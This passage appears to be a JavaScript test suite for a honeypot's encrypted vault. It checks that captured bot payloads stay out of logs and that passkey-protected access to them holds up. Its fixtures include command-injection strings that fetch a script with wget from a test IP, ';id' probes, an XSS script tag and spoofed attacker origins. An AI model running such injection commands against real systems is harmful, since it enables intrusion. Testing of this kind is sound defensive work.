// The vault: that what bots send is nowhere else, that what a real person may have sent
// opens for nobody but its owner, and that its window lets nobody in with one proof alone.
// Every request here is made up.
import { test } from "node:test";
import assert from "node:assert/strict";
import { withLabyrinth, forget } from "../../src/index.js";
import { VAULT, add, vaultOf, dropOld, forgetVault } from "../../src/vault.js";
import { WINDOW as LIMITS, vaultWindow, packKeys, tellAgain, unpackKeys } from "../../src/vault-window.js";
import { MOVE, moveSome } from "../../src/vault-move.js";
import { framed } from "../../src/frame.js";
import { vaultNow, dropOld as dropOldTable, sickVault } from "../../src/moved.js";
import { giveTicket, lostTickets, told, windowOf } from "../../src/vault-link.js";
import { PASSKEY, plainSignature, setupMark } from "../../src/passkey.js";
import { signTicket, readTicket } from "../../src/tickets.js";
import { HYBRID, PLAIN, makePair, openAsOwner, openRow, sealRow, wrapForOwner, readPublic } from "../../src/seal.js";
import { cleanCopy } from "../../src/copy.js";
import { forgetPayloads, keepPayload, payloads, readPayloads } from "../../src/payloads.js";
import { reopen } from "../../tools/vault-open.mjs";
import { oldNode } from "../../tools/node-version.mjs";
import { OWNER, WINDOW, authenticator, vaultFor, d1, keysMade } from "./vault-world.mjs";

const KEY = "k".repeat(40);
const NOW = Date.UTC(2026, 11, 28, 12);
const MARK = "MARIGOLD7";
const ask = (path, { method, body, headers = {}, host = "shop.example" } = {}) => new Request(`https://${host}${path}`, { method: method || (body === undefined ? "GET" : "POST"), body, headers });
const bytesOf = (body) => new TextEncoder().encode(body);
async function setUp(more = {}) {
  forget();
  forgetPayloads();
  const vault = await vaultFor();
  const lines = [];
  const env = { LABYRINTH_DB: d1(), LABYRINTH_VAULT: vault.binding, LABYRINTH_VAULT_SIGN: vault.sign, LABYRINTH_VAULT_URL: WINDOW, LABYRINTH_AE: { writeDataPoint: (r) => lines.push(r) }, LABYRINTH_MISS_AE: { writeDataPoint: (r) => lines.push(r) }, LABYRINTH_DELAY_MS: "1", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "1", ...more };
  return { vault, env, lines };
}
async function visit(request, env) {
  const jobs = [];
  const answer = await withLabyrinth(async () => new Response("no", { status: 404 })).fetch(request, env, { waitUntil: (p) => jobs.push(p) });
  await answer.arrayBuffer();
  for (let i = 0; i < jobs.length; i++) await jobs[i];
  return answer.status;
}
const dump = (db) => JSON.stringify(db.db.prepare("SELECT name FROM sqlite_master WHERE type = 'table'").all().map(({ name }) => db.db.prepare(`SELECT * FROM ${name}`).all().map((row) => Object.values(row).map((v) => (v instanceof Uint8Array ? Buffer.from(v).toString("latin1") : v)))));
const keep = (env, path, { body, headers, host, ...how } = {}, now = NOW) => {
  const bytes = body === undefined ? null : bytesOf(body);
  let json;
  try {
    json = JSON.parse(body);
  } catch {}
  return keepPayload(env, ask(path, { body, headers, host }), { sent: bytes && { bytes, text: body, length: bytes.length, json }, ...how }, now);
};

test("a word that was sent to a real site is nowhere but in the vault", async () => {
  const { vault, env, lines } = await setUp({ LABYRINTH_KEY: KEY });
  const said = [];
  const real = console.log;
  console.log = (...args) => said.push(args.join(" "));
  const headers = (more) => ({ "cf-connecting-ip": "203.0.113.9", cookie: `sid=${MARK}`, authorization: `Bearer ${MARK}`, referer: `https://elsewhere.example/?q=${MARK}`, ...more });
  const post = (path, body, type = "application/x-www-form-urlencoded") => ask(path, { body, headers: headers({ "content-type": type, "content-length": String(body.length) }) });
  try {
    await visit(post("/goform/x", `x=;wget http://192.0.2.7/a.sh&colour=${MARK}&password=${MARK}&${MARK}=1`), env);
    await visit(ask(`/a.php?x=;id&note=${MARK}&${MARK}=2`, { headers: headers() }), env);
    await visit(post("/v1/chat/completions", JSON.stringify({ model: "m", messages: [{ role: "user", content: `Hello, I am ${MARK}` }] }), "application/json"), env);
    await visit(post("/graphql", JSON.stringify({ query: `{ a(b: "${MARK}") { c } }` }), "application/json"), env);
    await visit(ask(`/.env/9f8e7d6c5b4a39281706f5e4d3c2b1a0${MARK}`, { headers: headers() }), env);
    await visit(ask(`/nothing/${MARK.toLowerCase()}4f8b2c1d9e7a6b5c3d2e/x`, { headers: headers() }), env);
  } finally {
    console.log = real;
  }
  const rows = await vault.raw();
  assert.ok(rows.length >= 4);
  for (const row of rows) assert.match(row.text + row.url, new RegExp(MARK));
  const outside = [dump(env.LABYRINTH_DB), JSON.stringify(lines), said.join("\n")];
  for (const text of outside) assert.doesNotMatch(text, new RegExp(MARK, "i"));
  // Nor does the vault itself write a letter of it down open.
  assert.doesNotMatch(dump(vault.env.LABYRINTH_VAULT_DB), new RegExp(MARK, "i"));
  const page = await (await payloads(null, env, { base: "/lab", session: { email: OWNER, role: "owner" }, token: "t" })).text();
  assert.doesNotMatch(page, new RegExp(MARK, "i"));
  assert.match(page, /locked in the vault/);
});

test("hot and cold: what a real person may have sent is locked for the owner alone", async () => {
  const { vault, env } = await setUp();
  const cases = [
    ["a plain form at a dead address", "/contact-old", { body: "name=Jane&note=Please+ring" }, false],
    ["a password at a dead address", "/old/login", { body: "email=jane@mail.example&password=Tr0ub4dor" }, false],
    ["bait", "/.env.old", { body: "a=1", bait: true }, true],
    ["a known attack", "/contact", { body: "x=;wget http://192.0.2.7/a" }, true],
    ["somebody caught before", "/contact", { body: "a=2", caught: true }, true],
    ["a planted password", "/contact", { body: "password=app-0123456789abcdef0123", plant: { place: 1, weeks: 2, value: "app-0123456789abcdef0123" } }, true],
    ["a host that is all made up", "/contact", { body: "name=Jane", made: true, host: "corp.example" }, true],
  ];
  for (const [name, path, how, hot] of cases) {
    const id = await keep(env, path, how);
    const row = vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT box IS NOT NULL AS hot FROM rows WHERE id = ?").get(id);
    assert.equal(Boolean(row.hot), hot, name);
    assert.equal((await readPayloads(env)).find((p) => p.id === id).hot, hot ? 1 : 0, name);
  }
});

test("a cold row does not open with every secret of the vault, and does with the owner's key", async () => {
  const { vault, env } = await setUp();
  const id = await keep(env, "/old/login", { body: `email=jane@mail.example&password=${MARK}` });
  const row = vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT * FROM rows WHERE id = ?").get(id);
  assert.equal(row.box, null);
  assert.equal(row.owner[0], HYBRID);
  await assert.rejects(openRow({ sealed: row.sealed, box: row.box }, { secret: vault.env.LABYRINTH_VAULT_SECRET, about: String(id) }), /only its owner/);
  // The pair of the vault itself is another one.
  await assert.rejects(openAsOwner(row, vault.env.LABYRINTH_VAULT_PAIR.split(" ")[0], String(id)));
  assert.match((await vault.raw())[0].text, new RegExp(MARK));
  // A row in another one's place does not open.
  await assert.rejects(openAsOwner(row, vault.own, String(id + 1)));
});

test("without the newer lock the older one is used, and nothing is ever kept open", async () => {
  const pair = await makePair();
  const keys = await readPublic(pair.public);
  const kem = keys.kem;
  keys.kem = null;
  const about = "7";
  try {
    const row = await sealRow(bytesOf("a"), { publicKey: pair.public, secret: KEY, about, open: false });
    assert.equal(row.owner[0], PLAIN);
    assert.equal(new TextDecoder().decode(await openAsOwner(row, pair.private, about)), "a");
  } finally {
    keys.kem = kem;
  }
  // A vault with a broken key takes nothing, and the dashboard keeps only the copy.
  const { vault, env } = await setUp();
  vault.env.LABYRINTH_VAULT_OWNER_KEY = "box1.AAAA";
  const id = await keep(env, "/a", { body: `x=;id&colour=${MARK}` });
  assert.ok(id > 0);
  assert.equal(vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM rows").get().n, 0);
  const [copy] = await readPayloads(env);
  assert.equal(copy.sealed, 0);
  assert.doesNotMatch(dump(env.LABYRINTH_DB) + dump(vault.env.LABYRINTH_VAULT_DB), new RegExp(MARK));
  const state = await vaultNow(env, NOW / 1000 + 60);
  assert.deepEqual(sickVault(state).map((p) => p.id), ["vault"]);
});

test("passwords: ours are named everywhere, common ones only where a bot sent them", async () => {
  const { env } = await setUp();
  const plant = "app-0123456789abcdef0123";
  const made = { made: true, host: "corp.example" };
  const get = async (path, how) => {
    const id = await keep(env, path, how);
    return (await readPayloads(env)).find((p) => p.id === id).secrets;
  };
  const [ours] = await get("/a", { body: `user=x&password=${plant}`, plant: { place: 1, weeks: 3, value: plant } });
  assert.deepEqual([ours.plant, ours.shown], [{ place: 1, weeks: 3 }, plant]);
  assert.equal((await get("/login", { ...made, body: "user=bob&password=S0meth1ngOdd!" }))[0].shown, "S0meth1ngOdd!");
  const [common] = await get("/wp-login.php", { bait: true, body: "log=bob&pwd=letmein" });
  assert.equal(common.shown, "letmein");
  const [odd] = await get("/wp-login.php", { bait: true, body: "log=bob&pwd=S0meth1ngOdd!" });
  assert.deepEqual([odd.shown, odd.length], [undefined, 13]);
  // The same one has the same sign wherever it is tried, so it can be counted.
  const [again] = await get("/admin/login", { bait: true, body: "log=ann&pwd=S0meth1ngOdd!" });
  assert.equal(odd.mark, again.mark);
  assert.match(odd.mark, /^[\w-]{12}$/);
  // From somebody who may be real not even a common one shows, nor how long it is.
  const [cold] = await get("/old/login", { body: "email=jane@mail.example&password=letmein" });
  assert.deepEqual([cold.shown, cold.length, cold.band], [undefined, undefined, "under 8"]);
  assert.equal(cold.mark, common.mark);
});

test("the dashboard cleans what the vault gives it, and drops what it does not know", () => {
  const dropped = [];
  const copy = cleanCopy({ id: 5, skeleton: 6, same: 7, kind: "command", outcome: "nonsense", hot: 0, host: "a.example", path: "/a/jane@mail.example", method: "GET<", raw: "everything", fields: ["cmd", "jane_doe_field"], fetches: [{ host: "evil.example", role: "load" }], secrets: [{ in: "password", shown: "letmein", mark: "x" }], user: "jane" }, dropped);
  assert.deepEqual(dropped, ["raw"]);
  assert.deepEqual([copy.outcome, copy.path, copy.method, copy.fields, copy.fetches, copy.user], ["other", "/a/{17}", "", ["cmd"], [], undefined]);
  assert.deepEqual([copy.secrets[0].shown, copy.secrets[0].mark], [undefined, ""]);
});

test("the way in can only add, and says nothing of what is there", async () => {
  const { vault } = await setUp();
  const send = (body, method = "POST") => add.fetch(new Request("https://vault/", { method, body }), vault.env, vault.ctx);
  assert.equal((await send(undefined, "GET")).status, 400);
  assert.equal((await send(new Uint8Array(VAULT.call + 1))).status, 400);
  const real = console.log;
  const said = [];
  console.log = (...args) => said.push(args.join(" "));
  try {
    assert.equal((await send(bytesOf(`\0\0\0\u0009{"${MARK}`))).status, 500);
  } finally {
    console.log = real;
  }
  assert.doesNotMatch(said.join(), new RegExp(MARK));
  assert.equal((await send(framed({ at: NOW / 1000, method: "GET", url: "https://a.example/plain", headers: [] }, new Uint8Array(0)))).status, 204);
  const got = await (await send(framed({ at: NOW / 1000, method: "GET", url: "https://a.example/a?x=;id", headers: [["host", "a.example"]] }, new Uint8Array(0)))).json();
  assert.deepEqual(Object.keys(got).sort(), ["copy", "endless", "full", "since", "sinceMissed"]);
});

test("the day's most, and what is old goes on both sides alike", async () => {
  const { vault, env } = await setUp();
  const was = { ...VAULT };
  Object.assign(VAULT, { perDay: [3, 2], perMinute: [100, 100] });
  try {
    for (let i = 0; i < 6; i++) await keep(env, `/a?x=;wget+http://192.0.2.7/${i}`, {}, NOW + i);
    for (let i = 0; i < 6; i++) await keep(env, "/login", { body: `username=admin&password=no${i}` }, NOW + i);
    const count = (db, table) => db.db.prepare(`SELECT count(*) AS n FROM ${table}`).get().n;
    assert.equal(count(vault.env.LABYRINTH_VAULT_DB, "rows"), 5);
    assert.equal(count(env.LABYRINTH_DB, "payloads"), 5);
    // Ninety-one days later.
    forgetVault();
    forgetPayloads();
    await keep(env, "/a?x=;id", {}, NOW + 91 * 86400e3);
    await Promise.all(vault.jobs);
    await keep(env, "/b?x=;id", {}, NOW + 91 * 86400e3 + 1000);
    assert.equal(count(vault.env.LABYRINTH_VAULT_DB, "rows"), 2);
    assert.equal(count(env.LABYRINTH_DB, "payloads"), 2);
    // Too much of it: the oldest go first.
    VAULT.bytes = 2500;
    await dropOld(vault.env, NOW / 1000 + 93 * 86400);
    assert.ok(count(vault.env.LABYRINTH_VAULT_DB, "rows") < 2);
  } finally {
    Object.assign(VAULT, was);
  }
});

// ---- the window -----------------------------------------------------------------------

const jar = () => {
  const held = new Map();
  return {
    take: (answer) => answer.headers.getSetCookie().forEach((c) => held.set(c.split("=")[0], c.split(";")[0])),
    get header() {
      return [...held.values()].join("; ");
    },
  };
};
const form = (path, said, { cookies = null, origin = WINDOW } = {}) => {
  const body = new URLSearchParams(said).toString();
  return new Request(`${WINDOW}${path}`, { method: "POST", body, headers: { "content-type": "application/x-www-form-urlencoded", "content-length": String(body.length), origin, ...(cookies ? { cookie: cookies.header } : {}) } });
};
const look = (vault, request, now = NOW) => vaultWindow(request, vault.env, vault.ctx, now);
const see = (vault, cookies, path, now) => look(vault, new Request(`${WINDOW}${path}`, { headers: { cookie: cookies.header } }), now);
const field = (html, name) => (new RegExp(`name="${name}" value="([^"]*)"`).exec(html) || [])[1];
const askedIn = (html) => JSON.parse(/data-ask="([^"]*)"/.exec(html)[1].replace(/&#(\d+);/g, (_, n) => String.fromCharCode(n)));
// The owner's passkey, as if it had been made already.
async function hasKey(vault, key = authenticator()) {
  const db = await vaultOf(vault.env);
  await db.prepare("INSERT INTO passkeys (id, who, alg, key, counted, at, made) VALUES (?, ?, ?, ?, 0, 1, 'before')").bind(key.id, OWNER, key.alg, key.key).run();
  return (vault.key = key);
}
// The whole way: { cookies, answer, page, token, ticket }. page: the one that asks for the
// passkey. twist: how the answer to it is wrong.
async function goIn(vault, env, ids, now = NOW, { who = OWNER, twist = {}, key } = {}) {
  if (!vault.key) await hasKey(vault);
  const cookies = jar();
  const { ticket, to } = await giveTicket(env, { ids, who }, now);
  assert.equal(to, WINDOW);
  const came = await look(vault, form("/ticket", { ticket }, { origin: "https://lab.example" }), now);
  cookies.take(came);
  if (came.status !== 303) return { cookies, answer: came, ticket };
  const page = await (await see(vault, cookies, "/open", now)).text();
  const token = field(page, "token");
  const said = { token, ask: field(page, "ask"), ...(key || vault.key).use(askedIn(page).question, twist) };
  const proved = await look(vault, form("/passkey", said, { cookies }), now);
  cookies.take(proved);
  return { cookies, page, token, ticket, said, answer: proved.status === 303 ? await see(vault, cookies, "/open", now) : proved };
}

test("with a ticket and a passkey a payload opens, as text and nothing else", async () => {
  const { vault, env } = await setUp();
  const body = `x=;wget http://192.0.2.7/a.sh&colour=<script>alert(1)</script>${MARK}\u202egnp`;
  const id = await keep(env, "/goform/x", { body });
  const { answer } = await goIn(vault, env, [id]);
  assert.equal(answer.status, 200);
  const text = await answer.text();
  assert.match(text, new RegExp(`<script>alert\\(1\\)</script>${MARK}\\\\u\\{202e\\}gnp`));
  assert.match(text, /^THE VAULT\. What a bot sent/);
  const has = (name) => answer.headers.get(name);
  assert.equal(has("content-type"), "text/plain; charset=utf-8");
  assert.equal(has("content-security-policy"), "default-src 'none'; sandbox; frame-ancestors 'none'");
  assert.deepEqual(["x-content-type-options", "cache-control", "referrer-policy", "access-control-allow-origin", "content-disposition"].map(has), ["nosniff", "no-store", "no-referrer", null, null]);
  // Bytes that are no text are shown as numbers.
  const file = Uint8Array.from([0x7f, 0x45, 0x4c, 0x46, 0, 1, 2, 3, 0, 0, 0, 0, 0xff, 0xfe]);
  const fileId = await keepPayload(env, ask("/up", { body: file }), { sent: { bytes: file, text: "", length: file.length }, bait: true }, NOW);
  assert.match(await (await goIn(vault, env, [fileId], NOW + 60e3)).answer.text(), /000000 {2}7f 45 4c 46 00/);
});

test("a browser says where the forms of the window come from", async () => {
  const { vault, env } = await setUp();
  await hasKey(vault);
  const id = await keep(env, "/a?x=;id");
  const cookies = jar();
  cookies.take(await look(vault, form("/ticket", { ticket: (await giveTicket(env, { ids: [id], who: OWNER }, NOW)).ticket })));
  const page = await look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: cookies.header } }));
  assert.match(await page.text(), /<form/);
  // With "no-referrer" it sends "Origin: null", and nobody could ever get in.
  assert.equal(page.headers.get("referrer-policy"), "same-origin");
  assert.equal((await look(vault, form("/passkey", { token: "x" }, { cookies, origin: "null" }))).status, 403);
});

test("nobody gets in with one proof alone, or with a ticket that is used, late or for somewhere else", async () => {
  const { vault, env } = await setUp();
  const id = await keep(env, "/a?x=;id", { bait: true });
  const [sign, at] = [vault.sign, NOW];
  const refusedWith = async (ticket, now = NOW) => {
    const answer = await look(vault, form("/ticket", { ticket }, { origin: "https://lab.example" }), now);
    assert.equal(answer.status, 403);
    assert.deepEqual(answer.headers.getSetCookie(), []);
  };
  const good = (await signTicket(sign, { ids: [id], who: OWNER, to: WINDOW }, at)).ticket;
  await refusedWith("");
  await refusedWith("abc.def");
  await refusedWith(`${good.slice(0, -3)}AAA`);
  await refusedWith((await signTicket((await makeOther()).private, { ids: [id], who: OWNER, to: WINDOW }, at)).ticket);
  await refusedWith((await signTicket(sign, { ids: [id], who: "other@example.com", to: WINDOW }, at)).ticket);
  await refusedWith((await signTicket(sign, { ids: [id], who: OWNER, to: "https://other.example" }, at)).ticket);
  await refusedWith((await signTicket(sign, { ids: [id], who: OWNER, to: WINDOW }, at)).ticket, at + 62e3);
  // Of the future: a ticket is never good for longer than a minute.
  await refusedWith((await signTicket(sign, { ids: [id], who: OWNER, to: WINDOW }, at + 600e3)).ticket);
  // Once only.
  assert.equal((await look(vault, form("/ticket", { ticket: good }))).status, 303);
  await refusedWith(good);
  // No ticket at all, and every other address.
  for (const path of ["/open", "/", "/rows", "/ticket"]) assert.ok((await look(vault, new Request(`${WINDOW}${path}`))).status >= 403, path);
  assert.equal((await look(vault, form("/passkey", { token: "x" }))).status, 403);
  // A ticket without the passkey shows the page that asks for it, and nothing that was sent.
  const half = await goIn(vault, env, [id], NOW, { key: authenticator() });
  assert.equal(half.answer.status, 403);
  const page = await see(vault, half.cookies, "/open");
  assert.match(await page.text(), /Use your passkey/);
  assert.match(page.headers.get("content-security-policy"), /^default-src 'none'; style-src 'unsafe-inline'; script-src 'nonce-[\w-]{22}'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'$/);
  // From another page, or without the sign in the form, a passkey does not count.
  const html = await (await see(vault, half.cookies, "/open")).text();
  const right = { token: half.token, ask: field(html, "ask"), ...vault.key.use(askedIn(html).question) };
  assert.equal((await look(vault, form("/passkey", right, { cookies: half.cookies, origin: "https://evil.example" }))).status, 403);
  assert.equal((await look(vault, form("/passkey", { ...right, token: "wrong" }, { cookies: half.cookies }))).status, 403);
  // Every cookie is made for its own purpose.
  const swapped = { header: half.cookies.header.replace("__Host-visit", "__Host-proof") };
  assert.equal((await look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: swapped.header } }))).status, 403);
  for (const path of ["/passkey/new", "/open"]) assert.doesNotMatch(await (await see(vault, swapped, path)).text(), /x=;id/);
  assert.equal(vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM opened WHERE what = 'opened'").get().n, 0);
  assert.equal((await look(vault, form("/passkey", right, { cookies: half.cookies }))).status, 303, "and the right one, sent rightly, does");
});
const makeOther = async () => (await import("../../src/tickets.js")).makeTicketPair();

test("a passkey counts for one payload, one ticket and one time", async () => {
  for (const alg of [-7, -8, -257]) {
    const { vault, env } = await setUp();
    await hasKey(vault, authenticator(alg));
    const id = await keep(env, "/a?x=;id", { bait: true });
    const other = await keep(env, "/b?x=;id", { bait: true });
    const good = await goIn(vault, env, [id]);
    assert.equal(good.answer.status, 200, String(alg));
    // The same answer again.
    assert.equal((await look(vault, form("/passkey", good.said, { cookies: good.cookies }))).status, 403);
    // Another payload asks again, and neither the answer nor the cookie of the first will do.
    const next = jar();
    next.take(await look(vault, form("/ticket", { ticket: (await giveTicket(env, { ids: [other], who: OWNER }, NOW)).ticket })));
    const page = await (await see(vault, next, "/open")).text();
    const mixed = { header: `${next.header}; ${good.cookies.header.split("; ").find((c) => c.startsWith("__Host-proof"))}` };
    assert.match(await (await see(vault, mixed, "/open")).text(), /Use your passkey/);
    const fresh = await (await see(vault, good.cookies, "/open")).text();
    assert.match(fresh, /^THE VAULT/);
    assert.equal((await look(vault, form("/passkey", { token: field(page, "token"), ask: good.said.ask, ...vault.key.use(askedIn(good.page).question) }, { cookies: next }))).status, 403);
    // Too late.
    const late = { token: field(page, "token"), ask: field(page, "ask"), ...vault.key.use(askedIn(page).question) };
    assert.equal((await look(vault, form("/passkey", late, { cookies: next }), NOW + (PASSKEY.asks + 1) * 1000)).status, 403);
    assert.equal((await look(vault, form("/passkey", late, { cookies: next }), NOW + 60e3)).status, 303);
  }
});

test("an answer that was given elsewhere, or by nobody, does not count, and the phone hears of it", async () => {
  const { vault, env } = await setUp();
  const told = [];
  vault.env.LABYRINTH_TOLD = { fetch: async (url, { body }) => (told.push(...JSON.parse(body)), Response.json({ done: JSON.parse(body).length })) };
  const id = await keep(env, "/a?x=;id", { bait: true });
  const wrong = {
    "another page": { origin: "https://vault.example.workers.dev.evil.example" },
    "another port": { origin: `${WINDOW}:8443` },
    "another address": { host: "example.workers.dev" },
    "nobody was there": { flags: 4 },
    "nobody was recognized": { flags: 1 },
    "the making of one": { type: "webauthn.create" },
    "in a frame": { client: { crossOrigin: true } },
    "in a frame of another page": { client: { topOrigin: "https://evil.example" } },
  };
  for (const [name, twist] of Object.entries(wrong)) assert.equal((await goIn(vault, env, [id], NOW, { twist })).answer.status, 403, name);
  // Signed by another key under the same name, and with something changed after that.
  assert.equal((await goIn(vault, env, [id], NOW, { key: { use: (...how) => ({ ...authenticator().use(...how), id: vault.key.id }) } })).answer.status, 403);
  assert.equal((await goIn(vault, env, [id], NOW, { key: { use: (...how) => ({ ...vault.key.use(...how), auth: vault.key.use(how[0], { counted: 9 }).auth }) } })).answer.status, 403);
  await Promise.all(vault.jobs);
  assert.equal(told.filter((t) => t.what === "wrong").length, Object.keys(wrong).length + 2);
  // One that counts has to go up: a copy of it does not.
  assert.equal((await goIn(vault, env, [id], NOW, { twist: { counted: 5 } })).answer.status, 200);
  for (const counted of [5, 4, 0]) assert.equal((await goIn(vault, env, [id], NOW, { twist: { counted } })).answer.status, 403, String(counted));
  assert.equal((await goIn(vault, env, [id], NOW, { twist: { counted: 6 } })).answer.status, 200);
  for (const bad of [[], [0x30, 0], [0x30, 4, 2, 1, 1, 2], [0x30, 6, 2, 1, 1, 3, 1, 1], [0x30, 7, 2, 1, 1, 2, 1, 1, 0]]) assert.throws(() => plainSignature(Uint8Array.from(bad)));
});

test("a passkey is only made with a setup key, two at most, and lost ones are replaced", async () => {
  const { vault, env } = await setUp();
  const events = () => vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT what FROM opened ORDER BY n").all().map((r) => r.what);
  const live = () => vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT id FROM passkeys WHERE gone = 0 ORDER BY at, id").all().map((r) => r.id).sort();
  const id = await keep(env, "/a?x=;id", { bait: true });
  const come = async (now) => {
    const cookies = jar();
    cookies.take(await look(vault, form("/ticket", { ticket: (await giveTicket(env, { ids: [id], who: OWNER }, now)).ticket }), now));
    return { cookies, page: await (await see(vault, cookies, "/open", now)).text() };
  };
  const say = async ({ cookies, page }, setup, now) => {
    const answer = await look(vault, form("/setup", { token: field(page, "token"), setup }, { cookies }), now);
    cookies.take(answer);
    return answer.status;
  };
  const make = async ({ cookies }, key, now, twist = {}) => {
    const answer = await see(vault, cookies, "/passkey/new", now);
    if (answer.status !== 200) return answer.status;
    const html = await answer.text();
    const asked = askedIn(html);
    assert.equal(asked.who, OWNER);
    return (await look(vault, form("/passkey/new", { token: field(html, "token"), ask: field(html, "ask"), ...key.make(asked.question, twist) }, { cookies }), now)).status;
  };
  // A ticket alone, which is what a stolen session of the dashboard gives, makes none.
  const one = await come(NOW);
  assert.match(one.page, /The setup key/);
  assert.doesNotMatch(one.page, /<script/);
  assert.equal(await make(one, authenticator(), NOW), 303);
  for (const guess of ["", "A".repeat(32), vault.env.LABYRINTH_VAULT_SETUP]) assert.equal(await say(one, guess, NOW), 403);
  assert.equal(await make(one, authenticator(), NOW), 303);
  assert.deepEqual(live(), []);
  assert.doesNotMatch(JSON.stringify(vault.env), new RegExp(vault.setup), "the vault has only its fingerprint");
  // With the setup key, typed with spaces and in small letters.
  assert.equal(await say(one, vault.setup.toLowerCase().match(/.{4}/g).join(" "), NOW), 303);
  for (const twist of [{ origin: "https://evil.example" }, { host: "evil.example" }, { flags: 0x41 }, { flags: 5 }, { type: "webauthn.get" }]) assert.equal(await make(one, authenticator(), NOW, twist), 403, JSON.stringify(twist));
  assert.equal(await make(one, { make: (question) => ({ ...authenticator().make(question), id: authenticator().id }) }, NOW), 403, "another name than it says itself");
  const [phone, spare, third] = [authenticator(), authenticator(-8), authenticator()];
  assert.equal(await make(one, phone, NOW), 303);
  assert.match(await (await see(vault, one.cookies, "/passkey/new", NOW)).text(), /second one on another device/);
  assert.equal(await make(one, spare, NOW + 60e3), 303);
  assert.equal((await see(vault, one.cookies, "/passkey/new", NOW + 60e3)).status, 303, "two and no more");
  assert.equal(await say(one, vault.setup, NOW + 60e3), 403);
  assert.deepEqual(live(), [phone.id, spare.id].sort());
  // Making one is not showing one.
  assert.match(await (await see(vault, one.cookies, "/open", NOW + 60e3)).text(), /Use your passkey/);
  for (const key of [phone, spare]) assert.equal((await goIn(Object.assign(vault, { key }), env, [id], NOW + 120e3)).answer.status, 200);
  // Both are lost: a new setup key, and the first passkey made with it shuts the old ones out.
  const lost = "B".repeat(32);
  vault.env.LABYRINTH_VAULT_SETUP = await setupMark(lost, true, NOW / 1000 + 200);
  const two = await come(NOW + 200e3);
  assert.equal(await say(two, lost, NOW + 200e3), 303);
  assert.deepEqual(live(), [phone.id, spare.id].sort());
  assert.equal(await make(two, third, NOW + 200e3), 303);
  assert.deepEqual(live(), [third.id]);
  assert.equal((await goIn(vault, env, [id], NOW + 220e3, { key: phone })).answer.status, 403);
  assert.equal((await goIn(vault, env, [id], NOW + 220e3, { key: third })).answer.status, 200);
  // An hour later the rest of that setup key is worth nothing.
  const three = await come(NOW + 3900e3);
  assert.equal(await say(three, lost, NOW + 3900e3), 403);
  assert.equal(events().filter((what) => what === "added").length, 3);
});

test("the only script of the vault is on pages without a word of what was sent", async () => {
  const { vault, env } = await setUp();
  const hot = await keep(env, `/a?x=;id&${MARK}=1`, { bait: true });
  const cold = await keep(env, "/old/login", { body: `email=jane@mail.example&password=${MARK}` });
  const { page, answer } = await goIn(vault, env, [hot]);
  assert.match(page, /<script nonce=/);
  assert.doesNotMatch(page, new RegExp(MARK));
  assert.doesNotMatch(answer.headers.get("content-security-policy"), /script/);
  const keysOnly = (await goIn(vault, env, [cold])).answer;
  assert.doesNotMatch(keysOnly.headers.get("content-security-policy"), /script/);
  assert.doesNotMatch(await keysOnly.text(), /<script/);
});

test("a cold row opens with the owner's key, which never comes near the vault", async () => {
  const { vault, env } = await setUp();
  const id = await keep(env, "/old/login", { body: `email=jane@mail.example&password=${MARK}` });
  const other = await keep(env, "/old/login", { body: `email=jane@mail.example&password=${MARK}2` });
  const { answer, cookies, token } = await goIn(vault, env, [id, other]);
  const page = await answer.text();
  assert.doesNotMatch(page, new RegExp(MARK));
  assert.match(page, /locked for you alone/);
  const asked = /readonly>([^<]+)</.exec(page)[1];
  assert.deepEqual(unpackKeys("asked", asked).rows.map(([n]) => n).sort(), [id, other].sort());
  const back = await reopen(asked, vault.saved);
  assert.doesNotMatch(back + asked, new RegExp(MARK));
  const stranger = await makePair();
  await assert.rejects(reopen(asked, `${stranger.private}.${vault.saved.slice(-20)}`));
  // Without the fingerprint of the vault, and for a text that asks for a key of somebody else.
  await assert.rejects(reopen(asked, vault.own), /not the whole/);
  const theirs = packKeys("asked", { ...unpackKeys("asked", asked), to: stranger.public });
  await assert.rejects(reopen(theirs, vault.saved), /^Error: STOP/);
  // Another row's key, a broken one, and one for another vault change nothing.
  const { rows } = unpackKeys("given", back);
  const pack = (list) => `given1.${Buffer.from(JSON.stringify({ v: 1, rows: list })).toString("base64url")}`;
  const give = (keys) => look(vault, form("/keys", { token, keys }, { cookies }));
  const wrong = await wrapForOwner(new Uint8Array(32), vault.env.LABYRINTH_VAULT_PAIR.split(" ")[1], `back|${id}`);
  for (const bad of ["", "given1.AAAA", pack([[rows[0][0], rows[1][1]]]), pack([[id, Buffer.from(wrong).toString("base64url")]]), pack([[12345, rows[0][1]]])]) assert.match(await (await give(bad)).text(), /did not fit/);
  assert.equal(vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT count(*) AS n FROM rows WHERE box IS NOT NULL").get().n, 0);
  assert.equal((await give(back)).status, 303);
  const open = await look(vault, new Request(`${WINDOW}/open`, { headers: { cookie: cookies.header } }));
  assert.match(await open.text(), new RegExp(`password=${MARK}`));
  assert.deepEqual(vault.env.LABYRINTH_VAULT_DB.db.prepare("SELECT what FROM opened ORDER BY n").all().map((r) => r.what), ["came", "key", "key", "hot", "hot", "opened"]);
});

test("every opening is written down on both sides, and one without a ticket of ours goes to the phone", async () => {
  const sent = [];
  const { vault, env } = await setUp({ LABYRINTH_KV: { get: async (key) => (key === "labyrinth/settings" ? { ntfy: { on: true, server: "https://ntfy.example", topic: "abcdefgh" } } : null), put: async () => {} } });
  vault.env.LABYRINTH_TOLD = { fetch: (url, init) => told.fetch(new Request(url, init), env) };
  const real = globalThis.fetch;
  globalThis.fetch = async (url, init) => (sent.push(JSON.parse(init.body)), new Response("{}"));
  try {
    const id = await keep(env, "/a?x=;id", { bait: true });
    const { cookies } = await goIn(vault, env, [id]);
    await Promise.all(vault.jobs);
    const changes = env.LABYRINTH_DB.db.prepare("SELECT who, what FROM changes").all();
    assert.deepEqual(changes.map((c) => ({ ...c })), [{ who: OWNER, what: `read payload ${id} in the vault` }]);
    assert.ok(env.LABYRINTH_DB.db.prepare("SELECT came FROM tickets").get().came > 0);
    assert.equal(sent.length, 0);
    // One that the dashboard never gave.
